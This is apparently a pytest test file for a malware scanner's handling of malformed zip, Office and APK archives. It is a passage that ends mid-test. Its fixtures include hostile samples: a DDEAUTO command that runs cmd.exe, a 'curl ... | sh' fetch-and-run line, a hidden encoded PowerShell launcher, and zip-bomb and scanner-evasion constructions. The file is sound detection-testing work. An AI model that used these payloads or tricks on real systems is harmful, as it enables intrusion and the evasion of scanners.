"""Zip archives that Python's zipfile refuses, opened the way other programs open them (zips.py)."""
import io
import random
import struct
import time
import zipfile
import zlib

import pytest

from zscan import apk, documents, zips
from zscan.archives import Budget, Limits, iter_members
from zscan.scanner import Scanner, zip_findings
from zscan.yara_engine import YaraEngine

import odd_zips
from odd_zips import DAMAGED, EVERY, ODD, checksum, layout, packed
from samples import (EICAR, build_apk, build_axml, build_docx, build_eml, encrypt_zip, field_runs, make_zip, manifest)

DDE = build_docx(field_runs('DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"'))
RUNS = "Document runs a command through DDE"
REPAIR = "Office file damaged so that Office has to repair it"
HIDES = "Zip structure that keeps some scanners out"
DAMAGE = "Damaged or unusual zip structure"
FILES = {"a.txt": b"the quick brown fox jumps over the lazy dog\n" * 40, "dir/b.bin": bytes(range(256)) * 9,
         "c": b"x", "empty": b""}


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def titles(rep) -> dict:
    return {f.title: f for f in rep.findings}


def about(rep) -> list:
    """What was found in a file's content. On Windows, a flagged file on disk (not one in an archive)
    also gets a note on its signature."""
    return [(f.title, f.severity) for f in rep.findings if f.source != "signature"]


def deflated(files) -> bytes:
    return make_zip(files, zipfile.ZIP_DEFLATED)


def raw_deflate(body: bytes) -> bytes:
    """Deflated data the way zip files hold it (zlib.compress can't do that before Python 3.11)."""
    pack = zlib.compressobj(wbits=-15)
    return pack.compress(body) + pack.flush()


def read_all(data: bytes) -> dict:
    """Every member that is read, by name."""
    return {m.name: m.data for m in iter_members(data, "zip", Budget(Limits())) if m.data is not None}


# ---------------------------------------------------------------- what is inside gets checked

@pytest.mark.parametrize("name", EVERY)
def test_a_document_is_checked(name):
    assert RUNS in {f.title for f in documents.ooxml_findings(EVERY[name](DDE))}


@pytest.mark.parametrize("name", EVERY)
def test_the_files_of_an_archive_are_read(name):
    got = read_all(EVERY[name](deflated(FILES)))
    if name == "name-not-utf8":
        assert got.pop([n for n in got if n.startswith("extra/")][0]) == b"x"
    if name.startswith("called-stored"):
        assert got.pop("empty") == b"\x03\x00"          # how deflate writes an empty file
        got["empty"] = b""
    assert got == FILES


@pytest.mark.parametrize("first, second", [("name-not-utf8", "own-magic"), ("cut-extra-field", "in-front"),
                                           ("new-version", "locked-in-directory-only"), ("patch", "no-end"),
                                           ("checksum", "directory-zeroed"), ("packed-small", "new-version"),
                                           ("size-small", "far-from-the-end"), ("other-names", "short-directory")])
def test_two_tricks_at_once(first, second):
    got = read_all(EVERY[second](EVERY[first](deflated(FILES))))
    if first == "name-not-utf8":
        assert got.pop([n for n in got if n.startswith("extra/")][0]) == b"x"
    assert got == FILES


@pytest.mark.parametrize("name", EVERY)
def test_an_app_is_checked(name):
    app = build_apk(build_axml(manifest("com.example.odd", ["READ_SMS"])))
    found, notes = apk.check(EVERY[name](app))
    assert "Android app com.example.odd" in {f.title for f in found} and notes == []


@pytest.mark.parametrize("name", ["no-directory", "new-version", "checksum", "in-front"])
def test_malware_inside_is_found(scanner, tmp_path, name):
    rep = scan(scanner, tmp_path, "a.zip", EVERY[name](deflated({"a.txt": b"hello", "b/eicar.com": EICAR})))
    assert rep.verdict == "malicious"
    assert [c.path.split("!")[-1] for c in rep.children] == ["a.txt", "b/eicar.com"]


# ---------------------------------------------------------------- what the structure itself says

@pytest.mark.parametrize("name", EVERY)
def test_what_a_document_gets_for_its_structure(scanner, tmp_path, name):
    rep = scan(scanner, tmp_path, "letter.docx", EVERY[name](build_docx()))
    got = {t: f.severity for t, f in titles(rep).items() if t in (REPAIR, HIDES, DAMAGE)}
    assert got == ({REPAIR: 3} if name in DAMAGED else {HIDES: 2} if name in ODD else {})
    assert rep.verdict == ("suspicious" if name in DAMAGED else "clean") and not rep.partly_scanned


@pytest.mark.parametrize("name", EVERY)
def test_other_archives_only_get_a_remark(scanner, tmp_path, name):
    rep = scan(scanner, tmp_path, "photos.zip", EVERY[name](deflated(FILES)))
    got = {t: f.severity for t, f in titles(rep).items() if t in (REPAIR, HIDES, DAMAGE)}
    assert got == ({DAMAGE: 1} if name in DAMAGED or name in ODD else {})
    assert rep.verdict == "clean" and rep.score == 0


@pytest.mark.parametrize("name", ["a.docx", "a.DOCM", "a.dotx", "a.doc", "a.rtf", "a.xlsx", "a.xlsb", "a.xltm", "a.xlam",
                                  "a.xls", "a.pptx", "a.ppsx", "a.ppam", "a.potx", "x.zip!b/a.docx"])
def test_names_office_opens(name):
    assert [f.title for f in zip_findings(zips.open(DAMAGED["no-end"](build_docx())), name)] == [REPAIR]


@pytest.mark.parametrize("name", ["f_00a31c", "a.zip", "docx", "a.docx.part", "a.docx!b.bin", "a.xps", "a.nupkg"])
def test_names_office_does_not_open(name):
    """Browser caches keep files without their names, and XPS files and .NET packages have the same parts."""
    assert [f.title for f in zip_findings(zips.open(DAMAGED["no-end"](build_docx())), name)] == [DAMAGE]


def test_an_office_name_alone_is_not_enough():
    assert [f.title for f in zip_findings(zips.open(DAMAGED["no-end"](deflated(FILES))), "a.docx")] == [DAMAGE]


def test_a_part_that_is_larger_than_it_says_is_padding(monkeypatch):
    monkeypatch.setattr(documents, "MAX_PART", 1_000_000)
    data = build_docx(" " * 3_000_000 + field_runs("DDEAUTO cmd /c calc"))
    for name in ("as-made", "size-small", "size-in-directory-small", "no-directory"):
        assert "Document is padded past what can be checked" in {f.title for f in documents.ooxml_findings(EVERY[name](data))}


@pytest.mark.parametrize("start", [b"\r\n", b"\xef\xbb\xbf", b" \n\n\t", bytes(16)])
def test_blank_lines_in_front_are_a_web_server_slip(start):
    """Web applications that print something before a download make Office complain: no malware."""
    assert [f.title for f in zip_findings(zips.open(start[:15] + build_docx()), "report.xlsx")] == [HIDES]


def test_an_app_with_an_odd_structure(scanner, tmp_path):
    """Android goes by the directory; tools that go by the entries' own headers fail (BadPack, 2024)."""
    app = build_apk(build_axml(manifest("com.example.odd")))
    for name in ("new-version", "other-methods", "other-names"):
        assert titles(scan(scanner, tmp_path, "a.apk", ODD[name](app)))[HIDES].severity == 2
    assert HIDES not in titles(scan(scanner, tmp_path, "b.apk", app))


@pytest.mark.parametrize("start", [b"Cr24" + struct.pack("<II", 3, 40) + bytes(40), b"JM\1\0"], ids=["crx", "jmod"])
def test_chrome_extensions_and_java_modules_are_unpacked(scanner, tmp_path, start):
    rep = scan(scanner, tmp_path, "a.crx", start + deflated({"manifest.json": b"{}", "eicar.com": EICAR}))
    assert rep.verdict == "malicious" and len(rep.children) == 2
    assert not titles(rep).keys() & {REPAIR, HIDES, DAMAGE}


def test_a_script_with_an_archive_behind_it_gets_both_checks(scanner, tmp_path):
    """A packed Python program, and a script that hides behind the archive it carries."""
    script = b"#!/usr/bin/env python3\n# curl http://203.0.113.9/x | sh\n"
    rep = scan(scanner, tmp_path, "tool.pyz", script + deflated({"__main__.py": b"print()", "eicar.com": EICAR}))
    assert rep.file_type == "script" and rep.verdict == "malicious"
    assert [c.path.split("!")[-1] for c in rep.children] == ["in-front-of-the-archive", "__main__.py", "eicar.com"]


def test_mail_with_an_archive_in_it_is_still_mail(scanner, tmp_path):
    eml = build_eml(attachments=[("a.docx", build_docx())])
    rep = scan(scanner, tmp_path, "a.eml", eml + build_docx())
    assert rep.file_type == "email"


# ---------------------------------------------------------------- a download that stopped

def test_a_cut_off_document_is_not_suspicious(scanner, tmp_path):
    whole = build_docx("<w:r><w:t>" + "".join(f"line {i * 7919} " for i in range(3000)) + "</w:t></w:r>")
    rep = scan(scanner, tmp_path, "report.docx", whole[:len(whole) * 2 // 3])
    assert titles(rep)[HIDES].severity == 2 and rep.verdict == "clean"
    assert "the end of the archive is missing" in rep.unscanned
    assert [c.path.split("!")[-1] for c in rep.children] == ["[Content_Types].xml", "_rels/.rels", "word/document.xml"]
    assert any(u.startswith("word/document.xml: only its first ") for u in rep.unscanned)


def test_a_zip_that_holds_nothing_readable():
    for data in (b"PK\x03\x04" + b"garbage" * 10, b"PK\x03\x04", b"PK\x05\x06", b"", b"PK\x05\x06" + bytes(10)):
        with pytest.raises(zipfile.BadZipFile):
            zips.open(data)
    empty = b"PK\x05\x06" + bytes(18)
    for data in (empty, b"something in front" + empty):
        assert zips.open(data).infolist() == [] and zips.open(data).odd == ""


@pytest.mark.parametrize("name, why", [
    ("new-version", "an entry asks for zip file version 25.5"),
    ("name-not-utf8", "an entry's name is not valid UTF-8"),
    ("patch", "entries claim to be patches"),
    ("strong", "entries claim strong encryption, but are not encrypted"),
    ("locked-in-directory-only", "entries are marked as password-protected, but not in their own headers"),
    ("other-names", "entries have other names in their own headers"),
    ("other-methods", "entries give another compression method in their own headers"),
    ("short-directory", "its directory is not where its end record says"),
    ("own-magic", "entries are not where its directory says"),
    ("no-directory", "it has no directory of its files"),
    ("in-front", "something stands in front of it"),
])
def test_what_is_odd(name, why):
    assert zips.open(EVERY[name](deflated(FILES))).odd == why


# ---------------------------------------------------------------- reading entries

def streamed(files, method=zipfile.ZIP_DEFLATED, mark=True) -> bytes:
    """An archive written without knowing sizes in advance: they follow each entry's data, after a
    mark ("PK\\7\\8") or not. No directory."""
    out = bytearray()
    for name, body in files.items():
        raw = raw_deflate(body) if method == zipfile.ZIP_DEFLATED else body
        out += struct.pack("<4sHHHIIIIHH", b"PK\x03\x04", 20, 8, method, 0, 0, 0, 0, len(name), 0) + name.encode() + raw
        out += (b"PK\x07\x08" if mark else b"") + struct.pack("<III", zlib.crc32(body), len(raw), len(body))
    return bytes(out)


@pytest.mark.parametrize("mark", [True, False], ids=["mark", "no-mark"])
def test_sizes_after_the_data(mark):
    data = streamed(FILES, mark=mark)
    assert read_all(data) == FILES
    infos = zips.open(data).infolist()
    assert [(i.filename, i.file_size, i.CRC) for i in infos] == [(n, len(b), zlib.crc32(b)) for n, b in FILES.items()]


def test_sizes_after_stored_data():
    assert read_all(streamed(FILES, zipfile.ZIP_STORED)) == FILES
    # Without sizes, stored data goes up to the next mark, whatever that says.
    assert read_all(streamed({"a": b"one PK\x07\x08" + bytes(20)}, zipfile.ZIP_STORED)) == {"a": b"one "}
    assert zips.open(streamed({"a": b"x" * 100}, zipfile.ZIP_STORED)[:-40]).cut


def test_only_as_much_is_read_as_asked_for():
    body = b"".join(b"%d," % (i * i) for i in range(30000))
    for name in ("as-made", "packed-small", "checksum", "size-small"):
        z = zips.open(EVERY[name](deflated({"a": body})))
        for limit in (1, 5000, 100_000):
            assert z.content(z.getinfo("a"), limit)[0] == body[:limit]


@pytest.mark.parametrize("compression", [zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED])
def test_an_archive_in_a_damaged_archive(compression):
    """The headers of the inner archive are data of the outer one."""
    inner = make_zip({"x.txt": b"x" * 99, "y.txt": b"y" * 99}, zipfile.ZIP_STORED)
    files = {"in.zip": inner, "z.txt": b"z"}
    for name in ("no-directory", "directory-zeroed", "no-end", "end-points-nowhere"):
        assert read_all(DAMAGED[name](make_zip(files, compression))) == files


@pytest.mark.parametrize("method", [zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA], ids=["bzip2", "lzma"])
def test_other_methods(method):
    data = make_zip(FILES, method)
    for name in ("as-made", "new-version", "no-directory", "patch", "other-names"):
        assert read_all(EVERY[name](data)) == FILES


def zip64(files) -> bytes:
    """An archive with zip64 sizes, offsets and end records throughout, as some tools always write them."""
    out, listing = bytearray(), bytearray()
    for name, body in files.items():
        raw, at = raw_deflate(body), len(out)
        both = b"UT\1\0\0" + struct.pack("<HHQQ", 1, 16, len(body), len(raw))      # behind a time stamp
        out += struct.pack("<4sHHHIIIIHH", b"PK\x03\x04", 45, 0, 8, 0, zlib.crc32(body), 0xFFFFFFFF, 0xFFFFFFFF,
                           len(name), len(both)) + name.encode() + both + raw
        both = b"UT\1\0\0" + struct.pack("<HHQQQ", 1, 24, len(body), len(raw), at)
        listing += struct.pack("<4sHHHHIIIIHHHHHII", b"PK\x01\x02", 45, 45, 0, 8, 0, zlib.crc32(body), 0xFFFFFFFF,
                               0xFFFFFFFF, len(name), len(both), 0, 0, 0, 0, 0xFFFFFFFF) + name.encode() + both
    at = len(out)
    out += listing
    end = len(out)
    out += struct.pack("<4sQHHIIQQQQ", b"PK\x06\x06", 44, 45, 45, 0, 0, len(files), len(files), len(listing), at)
    out += struct.pack("<4sIQI", b"PK\x06\x07", 0, end, 1)
    return bytes(out + struct.pack("<4sHHHHIIH", b"PK\x05\x06", 0, 0, 0xFFFF, 0xFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0))


def test_zip64():
    data = zip64(FILES)
    assert read_all(data) == FILES and zips.open(data).odd == ""
    # zipfile stops at the version; without its directory; and with a wrong directory size in both ends.
    at = data.index(b"PK\x01\x02")
    newer = data[:at + 6] + b"\xff" + data[at + 7:]
    assert read_all(newer) == FILES and "version" in zips.open(newer).odd
    assert read_all(data[:at]) == FILES and zips.open(data[:at]).damaged


def with_packed(raw: bytes, body: bytes) -> bytes:
    """An archive of a.txt, whose data is raw (deflated by the caller) and unpacks to body, and b.txt."""
    data = bytearray(make_zip({"a.txt": raw, "b.txt": b"next"}, zipfile.ZIP_STORED))
    for at, shift in ((data.index(b"PK\x03\x04"), 0), (data.index(b"PK\x01\x02"), 2)):
        struct.pack_into("<H", data, at + 8 + shift, zipfile.ZIP_DEFLATED)
        struct.pack_into("<I", data, at + 14 + shift, zlib.crc32(body))
        struct.pack_into("<I", data, at + 22 + shift, len(body))
    return bytes(data)


def test_unfinished_data_is_fine_when_it_checks_out():
    """Some tools end the packed data without marking its last block."""
    pack = zlib.compressobj(wbits=-15)
    body = b"never finished\n" * 50
    z = zips.open(with_packed(pack.compress(body) + pack.flush(zlib.Z_SYNC_FLUSH), body))
    assert z.content(z.getinfo("a.txt"), 1 << 20) == (body, "")


def test_data_that_breaks_off_is_read_up_to_there(scanner, tmp_path):
    first, second = b"echo hello\n" * 400, bytes(range(256)) * 300
    pack = zlib.compressobj(0, wbits=-15)                       # in blocks, each with its length in front
    raw = pack.compress(first) + pack.flush(zlib.Z_FULL_FLUSH)
    raw += b"\x00\x10\x00\xff\xff" + second                    # a block whose two lengths don't agree
    rep = scan(scanner, tmp_path, "a.zip", with_packed(raw, first + second))
    assert [c.path.split("!")[-1] for c in rep.children] == ["a.txt", "b.txt"]
    size = rep.children[0].size
    assert len(first) - 1024 <= size <= len(first)
    assert f"a.txt: only its first {size:,} bytes could be read" in rep.unscanned


def test_wrong_sizes_of_stored_data():
    """The directory's size is too small: the one in the entry's own header counts if the next entry
    or the directory comes right after it."""
    body, name = b"0123456789" * 9, "packed-in-directory-small"
    for data in (make_zip({"a": body}, 0), make_zip({"a": body, "b": body}, 0)):
        z = zips.open(EVERY[name](data))
        for info in z.infolist():
            assert z.content(info, 1000) == (body, "a size or checksum about it is wrong")
            assert z.content(info, 50)[0] == body[:50]
    big = checksum(1)(packed(1 << 20, "local")(make_zip({"a": body, "b": body}, 0)))
    z = zips.open(big)
    assert z.content(z.getinfo("a"), 1000)[0] == body


def test_stored_data_that_starts_like_packed_data():
    body = raw_deflate(b"not this") + b"but all of this"
    z = zips.open(checksum(1)(make_zip({"a": body}, 0)))
    assert z.content(z.getinfo("a"), 1000)[0] == body


def test_data_that_does_not_unpack_at_all(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "a.zip", with_packed(b"\xff" * 50, b"hello"))
    assert [c.path.split("!")[-1] for c in rep.children] == ["b.txt"]
    assert any(u.startswith("a.txt: unreadable: BadZipFile: its data can't be unpacked") for u in rep.unscanned)


def test_a_wrong_checksum_is_mentioned(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "a.zip", EVERY["checksum"](deflated({"a.txt": b"hello", "b.txt": b"there"})))
    got = titles(rep)["Damaged archive members, read all the same"]
    assert got.severity == 1 and got.detail == "2, e.g. a.txt: a size or checksum about it is wrong"
    assert not rep.partly_scanned and rep.verdict == "clean"


def test_an_entry_that_is_not_where_the_directory_says(scanner, tmp_path):
    data = bytearray(deflated({"a.txt": b"hello", "b.txt": b"there"}))
    entries, _ = layout(data)
    own, = struct.unpack_from("<I", data, entries[1] + 42)
    struct.pack_into("<I", data, entries[1] + 42, len(data) + 7)
    rep = scan(scanner, tmp_path, "a.zip", bytes(data))         # found by its own header
    assert [c.path.split("!")[-1] for c in rep.children] == ["a.txt", "b.txt"]
    assert any(u.startswith("b.txt: unreadable") for u in rep.unscanned)
    data[own:own + 35] = bytes(35)
    for at in (len(data) + 7, own, own + 3):                    # no such header
        struct.pack_into("<I", data, entries[1] + 42, at)
        rep = scan(scanner, tmp_path, "b.zip", bytes(data))
        assert [c.path.split("!")[-1] for c in rep.children] == ["a.txt"]
        assert "b.txt: unreadable: BadZipFile: it is not where the archive's directory says" in rep.unscanned
        assert titles(rep)[DAMAGE].detail.startswith("entries are not where its directory says")


def test_end_records_that_lead_nowhere(monkeypatch):
    """Behind the real one. A directory is read once, however many end records lead to it."""
    data = ODD["new-version"](deflated(FILES))
    entry = struct.pack("<4sHHHHIIIIHHHHHII", b"PK\x01\x02", 20, 20, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0x7000) + b"x"
    end = struct.pack("<4sHHHHIIH", b"PK\x05\x06", 0, 0, 1, 1, len(entry), len(data), 0)
    read, central = [], zips._central
    monkeypatch.setattr(zips, "_central", lambda data, at, moved: read.append(at) or central(data, at, moved))
    for tail in (b"PK\x05\x06" + b"\xff" * 30, entry + end, entry + end * 9):
        read.clear()
        z = zips.open(data + tail)
        assert z.namelist() == list(FILES) and (z.left_out, z.damaged) == (0, False)
        assert len(read) <= 3
    assert zips.open(data + entry + end * 20).damaged                    # so many are too many
    # The end record gives the place of the real directory, and there is another one in front of it.
    end = struct.pack("<4sHHHHIIH", b"PK\x05\x06", 0, 0, 9, 9, len(entry) * 9, layout(data)[0][0], 0)
    z = zips.open(data + entry * 9 + end)
    assert z.namelist() == list(FILES) and (z.left_out, z.damaged) == (0, False)


# ---------------------------------------------------------------- files the directory leaves out

FIRST, SECOND = {"a.txt": b"one", "both.txt": b"first"}, {"both.txt": b"second", "eicar.com": EICAR}


@pytest.mark.parametrize("gap", [b"", b"\0" * 100, b"PK\x03\x04 but no header" * 3], ids=["", "zeros", "magic"])
@pytest.mark.parametrize("malware", ["in the first", "in the second"])
def test_two_archives_in_a_row(scanner, tmp_path, gap, malware):
    """7-Zip shows the files of the first, Python and at times Windows those of the second."""
    parts = (SECOND, FIRST) if malware == "in the first" else (FIRST, SECOND)
    rep = scan(scanner, tmp_path, "invoice.zip", gap.join(map(deflated, parts)))
    assert rep.verdict == "malicious" and len(rep.children) == 4
    assert titles(rep)[HIDES].severity == 2 and "leaves out" in titles(rep)[HIDES].detail


def test_an_archive_without_a_directory_behind_a_good_one():
    data = deflated(FIRST) + DAMAGED["no-directory"](deflated(SECOND))
    assert set(read_all(data)) == {"a.txt", "both.txt", "eicar.com"} and zips.open(data).left_out == 2


def test_an_archive_kept_in_a_damaged_document(scanner, tmp_path):
    """The only directory in the file belongs to the archive inside."""
    inner = make_zip({"x.txt": b"x", "[Content_Types].xml": b"<Types/>"}, zipfile.ZIP_STORED)
    whole = build_docx(field_runs('DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"'))
    with zipfile.ZipFile(tmp_path / "a.docx", "w") as z:
        for name, body in read_all(whole).items():
            z.writestr(name, body)
        z.writestr("word/embeddings/a.xlsx", inner)
    data = DAMAGED["no-directory"]((tmp_path / "a.docx").read_bytes())
    assert zipfile.ZipFile(io.BytesIO(data)).namelist() == ["x.txt", "[Content_Types].xml"]
    rep = scan(scanner, tmp_path, "b.docx", data)
    assert {REPAIR, RUNS} <= titles(rep).keys() and rep.verdict == "malicious"
    assert "word/embeddings/a.xlsx" in [c.path.split("!")[-1] for c in rep.children]


def test_headers_in_the_data_of_listed_entries_are_not_entries():
    inner = make_zip({"x.txt": b"x" * 99}, zipfile.ZIP_STORED)
    data = make_zip({"a.zip": inner, "b.zip": inner}, zipfile.ZIP_STORED)
    assert zips.open(data).namelist() == ["a.zip", "b.zip"] and zips.open(data).odd == ""
    z = zips.open(ODD["own-magic"](data))
    assert z.namelist() == ["a.zip", "b.zip"] and z.left_out == 0


def test_a_size_that_runs_past_the_end_hides_nothing():
    """In an archive without a directory, the size in an entry's own header says where to look for the next."""
    for compression in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED):
        data = packed(0x7FFFFFFF)(make_zip(FILES, compression))
        z = zips.open(DAMAGED["no-directory"](data))
        assert z.namelist() == list(FILES) and not z.cut
        assert {i.filename: z.content(i, 1 << 20)[0] for i in z.infolist()} == FILES


def test_the_last_entry_is_read_whatever_sizes_it_gives():
    data = bytearray(DAMAGED["no-directory"](make_zip({"a.txt": b"hello", "z.txt": b"world"}, zipfile.ZIP_STORED)))
    struct.pack_into("<II", data, data.index(zips.LOCAL, 4) + 18, 0x7FFFFFFF, 0x7FFFFFFF)
    assert read_all(bytes(data)) == {"a.txt": b"hello", "z.txt": b"world"}


def test_an_empty_entry_with_something_else_after_it_stays_empty():
    data = DAMAGED["no-directory"](make_zip({"empty": b"", "a.txt": b"hello"}, zipfile.ZIP_STORED))
    second = data.index(zips.LOCAL, 4)
    assert read_all(data[:second] + b"something else" + data[second:]) == {"empty": b"", "a.txt": b"hello"}


def test_a_header_at_the_very_end_that_is_cut_off():
    data = deflated(FILES)
    last = struct.pack("<4sHHHIIIIHH", b"PK\x03\x04", 20, 0, 8, 0, 0, 9, 9, 200, 0) + b"name"
    assert zips.open(data + last).odd == "" and zips.open(data + last).namelist() == list(FILES)
    z = zips.open(DAMAGED["no-directory"](data) + last)
    assert z.cut and z.namelist() == list(FILES)
    # What looks like one, and a real entry after it.
    for more in (streamed({"z": b"z"}), DAMAGED["no-directory"](deflated({"z": b"z"}))):
        z = zips.open(DAMAGED["no-directory"](data) + last + more)
        assert not z.cut and z.namelist() == [*FILES, "z"]


def test_empty_headers_that_fill_holes():
    """Android's build tools put headers without a name where an updated file was."""
    hole = struct.pack("<4sHHHIIIIHH", b"PK\x03\x04", 0, 0, 0, 0, 0, 0, 0, 0, 70) + bytes(70)
    data = bytearray(deflated({"a.txt": b"hello"}))
    entries, end = layout(data)
    struct.pack_into("<I", data, entries[0] + 42, len(hole))
    struct.pack_into("<I", data, end + 16, entries[0] + len(hole))
    z = zips.open(hole + bytes(data))
    assert z.namelist() == ["a.txt"] and (z.odd, z.left_out) == ("", 0)


# ---------------------------------------------------------------- limits

def test_a_header_that_says_less_than_there_is():
    """Counted in full against the limits; past those of one member it is a zip-bomb sign."""
    data = EVERY["size-small"](deflated({"a.bin": bytes(3 << 20), "b.txt": b"x" * 20}))
    budget = Budget(Limits(max_member_bytes=4 << 20))
    got = {m.name: m for m in iter_members(data, "zip", budget)}
    assert len(got["a.bin"].data) == 3 << 20 and budget.used == (3 << 20) + 20
    got = {m.name: m for m in iter_members(data, "zip", Budget(Limits(max_member_bytes=2 << 20)))}
    assert got["a.bin"].data is None and got["a.bin"].bomb == 3 and got["b.txt"].data == b"x" * 20
    budget = Budget(Limits(max_total_bytes=2 << 20))
    got = {m.name: m for m in iter_members(data, "zip", budget)}
    assert got["a.bin"].data is None and got["a.bin"].bomb == 0 and "more than" in got["a.bin"].note
    assert got["b.txt"].data == b"x" * 20 and budget.used <= 2 << 20


def test_overlapping_entries_in_an_odd_archive(scanner, tmp_path):
    data = bytearray(make_zip({"a.txt": b"A" * 5000, "b.txt": b"B" * 5000}, zipfile.ZIP_STORED))
    entries, _ = layout(data)
    data[entries[1] + 42:entries[1] + 46] = data[entries[0] + 42:entries[0] + 46]
    rep = scan(scanner, tmp_path, "a.zip", ODD["new-version"](bytes(data)))
    assert "overlapping entries" in titles(rep)["Possible zip bomb"].detail and rep.children == []


def test_overlapping_entries_behind_a_file_the_directory_leaves_out(scanner, tmp_path):
    """The data of a.txt runs over b.txt, as in the best-known zip bombs."""
    data = bytearray(make_zip({"a.txt": b"A" * 5000, "b.txt": b"B" * 5000}, zipfile.ZIP_STORED))
    entries, _ = layout(data)
    for at in (18, 22, entries[0] + 20, entries[0] + 24):
        struct.pack_into("<I", data, at, 10_035)
    rep = scan(scanner, tmp_path, "a.zip", streamed({"front.txt": b"x"}) + bytes(data))
    assert "overlapping entries" in titles(rep)["Possible zip bomb"].detail and rep.children == []


def test_measuring_stops(monkeypatch):
    """Where entries without sizes end is found by unpacking them, up to a limit."""
    monkeypatch.setattr(zips, "MAX_MEASURED", 4 << 20)
    files = {f"{i}.bin": bytes(3 << 20) for i in range(4)}
    infos = zips.open(streamed(files)).infolist()
    assert [i.file_size for i in infos] == [3 << 20] * 4          # the mark gives the sizes of the rest
    data = streamed(files, mark=False)
    infos = zips.open(data).infolist()
    assert [i.file_size == 3 << 20 for i in infos] == [True, False, False, False]
    assert read_all(data) == files                                # they are read all the same
    monkeypatch.setattr(zips, "MAX_ENTRIES", 2)
    assert len(zips.open(data).infolist()) == 2


def own_header(name: bytes, method=0, flags=0, packed=0) -> bytes:
    """An entry's own header, with a checksum that is wrong."""
    return struct.pack("<4sHHHIIIIHH", zips.LOCAL, 20, flags, method, 0, 1, packed, packed, len(name), 0) + name


def nameless(count: int) -> bytes:
    """Entries that the directory lists, though their own headers have no name."""
    files, directory = own_header(b"") * count, bytearray()
    for i in range(count):
        name = b"%d" % i
        directory += struct.pack("<4s6H3I5H2I", zips.CENTRAL, 20, 20, 0, 0, 0, 0, 0, 0, 0, len(name), 0, 0, 0, 0, 0,
                                 i * 30) + name
    return files + directory + struct.pack("<4s4H2IH", zips.END, 0, 0, count, count, len(directory), len(files), 0)


def endless(count: int) -> bytes:
    """Entries without a directory, each of which says that it goes on almost to the end of the file."""
    tail = bytes(16 << 20)
    return b"".join(own_header(b"a", packed=31 * i + len(tail) - 1) for i in reversed(range(count))) + tail


def block(n: int) -> bytes:
    """What stands in front of n bytes that deflated data holds as they are."""
    return b"\0" + struct.pack("<HH", n, n ^ 0xFFFF)


def unending(count: int, tail=(block(65535) + bytes(65535)) * 256) -> bytes:
    """Entries without a directory, each unpacking to all of what comes after it: 16 MB of blocks."""
    return b"".join(own_header(b"a", method=8, flags=8) + block(36 * i) for i in reversed(range(count))) + tail


def silent(count: int) -> bytes:
    """The same with blocks that hold nothing."""
    return unending(count, block(0) * 1_000_000)


@pytest.mark.parametrize("make, count", [(nameless, 20_000), (endless, 3000), (unending, 1500), (silent, 1500)])
def test_no_archive_keeps_the_reader_busy(make, count):
    """The file was gone through once for every entry: a few MB took hours."""
    data = make(count)
    start = time.perf_counter()
    assert len(zips.open(data).infolist()) == count
    assert time.perf_counter() - start < 5


# ---------------------------------------------------------------- password-protected members

@pytest.mark.parametrize("method", ["classic", "aes256"])
@pytest.mark.parametrize("name", ["new-version", "no-directory", "in-front", "junk-in-directory"])
def test_a_password_opens_members_of_an_odd_archive(method, name):
    data = EVERY[name](encrypt_zip({"a.js": b"var a = 1;", "b.txt": b"x" * 500}, "s3cret", method))
    budget = Budget(Limits())
    assert [(m.data, m.encrypted) for m in iter_members(data, "zip", budget)] == [(None, True)] * 2
    budget.passwords = ("wrong", "s3cret")
    assert [(m.name, m.data, m.password) for m in iter_members(data, "zip", budget)] == \
        [("a.js", b"var a = 1;", "s3cret"), ("b.txt", b"x" * 500, "s3cret")]


# ---------------------------------------------------------------- something in front

def test_how_much_stands_in_front():
    plain, office = deflated(FILES), build_docx()
    assert zips.lead(plain) == zips.lead(office) == zips.lead(make_zip({"a": b"a", "word/b": b"b"})) == 0  # from the start
    for front in (b"x", b"Dear customer,\r\n" * 99, bytes(5000)):
        assert zips.lead(front + plain) == zips.lead(front + office) == len(front)
    assert zips.lead(b"x" + office[:-30]) == 1                  # an Office file counts without its end
    decoy = b"PK\x03\x04 is how zip files start" + bytes(40)
    assert zips.lead(decoy[1:] + decoy + plain) == zips.lead(decoy[1:] + decoy + office) == 2 * len(decoy) - 1


@pytest.mark.parametrize("data", [
    b"", b"PK", b"x" * 100, b"x" + b"PK\x03\x04", b"x" + b"PK\x03\x04" + b"y" * 40,
    b"The magic PK\x03\x04 starts a zip file, and PK\x05\x06 ends one. " * 5,
    b"x" + deflated({"a.txt": b"hello"}) + b"more data follows",       # an archive inside something else
    b"x" + deflated({"a.txt": b"hello"})[:-10],
    b"x" * (zips.MAX_LEAD + 1) + deflated({"a.txt": b"hello"}),
    b"x" + DAMAGED["no-directory"](deflated({"a.txt": b"hello"})),
])
def test_what_is_not_an_archive_with_something_in_front(data):
    assert zips.lead(data) == 0


def test_a_script_in_front_of_an_archive_is_a_file_of_its_own(scanner, tmp_path):
    """Much compressed data behind it doesn't keep any check from it."""
    script = b"@echo off\r\npowershell -nop -w hidden -enc " + b"SQBFAFgA" * 20 + b"\r\n"
    alone = scan(scanner, tmp_path, "a.bat", script)
    for size in (50, 50_000):
        rep = scan(scanner, tmp_path, "b.bat", script + make_zip({"a.bin": random.Random(1).randbytes(size)}))
        front, inner = rep.children
        assert front.path.endswith("b.bat!in-front-of-the-archive") and inner.path.endswith("b.bat!a.bin")
        assert about(front) == about(alone) != []
        assert rep.verdict == alone.verdict == "suspicious"
    # Blank lines and other data in front aren't.
    for data in (b"\r\n \r\n", b"Cr24" + bytes(range(256))):
        assert len(scan(scanner, tmp_path, "c", data + deflated({"a.txt": b"hello"})).children) == 1


def test_entropy_is_that_of_what_stands_in_front(scanner, tmp_path):
    noise = random.Random(1).randbytes
    big = make_zip({"a.bin": noise(50_000)})
    for front, warned in ((b"JM\1\0", False), (b"Cr24" + noise(900), False), (b"\1" + noise(9000), True)):
        rep = scan(scanner, tmp_path, "a.bin", front + big)
